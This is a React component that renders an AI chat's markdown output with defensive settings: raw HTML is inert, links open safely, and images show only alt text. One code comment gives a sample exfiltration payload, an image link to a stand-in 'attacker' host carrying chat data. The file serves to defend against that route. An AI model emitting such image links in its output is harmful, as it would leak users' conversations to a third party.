'use client';

import {memo} from "react";
import ReactMarkdown, {type Components} from "react-markdown";
import remarkGfm from "remark-gfm";
import rehypeHighlight from "rehype-highlight";
import CodeBlock from "@/components/chat/CodeBlock";

// NOTE: no rehype-raw — raw HTML in model output is rendered as inert text, and react-markdown's
// default urlTransform drops javascript: URLs. Content is markdown, never HTML (spec §3.1).
const components: Components = {
    a: ({href, children}) => (
        <a href={href} target="_blank" rel="noopener noreferrer nofollow" className="text-primary underline underline-offset-2">
            {children}
        </a>
    ),
    // Model output could embed `![x](https://attacker/?q=<chat data>)`; auto-loading it would exfiltrate. Show alt text only.
    img: ({alt}) => <span className="text-foreground-600">{alt}</span>,
    pre: ({children}) => <CodeBlock>{children}</CodeBlock>,
    table: ({children}) => (
        <div className="my-3 overflow-x-auto">
            <table className="w-full text-sm">{children}</table>
        </div>
    ),
};

function MarkdownContentBase({content}: {content: string}) {
    return (
        <div className="prose prose-sm max-w-none break-words text-foreground-800 dark:prose-invert
            prose-p:my-2 prose-headings:text-foreground-800 prose-strong:text-foreground-800
            prose-code:rounded prose-code:bg-content3 prose-code:px-1 prose-code:py-0.5
            prose-code:before:content-none prose-code:after:content-none
            [&_pre_code]:bg-transparent [&_pre_code]:p-0">
            <ReactMarkdown
                remarkPlugins={[remarkGfm]}
                rehypePlugins={[[rehypeHighlight, {detect: false, ignoreMissing: true}]]}
                components={components}
            >
                {content}
            </ReactMarkdown>
        </div>
    );
}

/** Memoised: while streaming only the last bubble's `content` changes. */
const MarkdownContent = memo(MarkdownContentBase);
export default MarkdownContent;
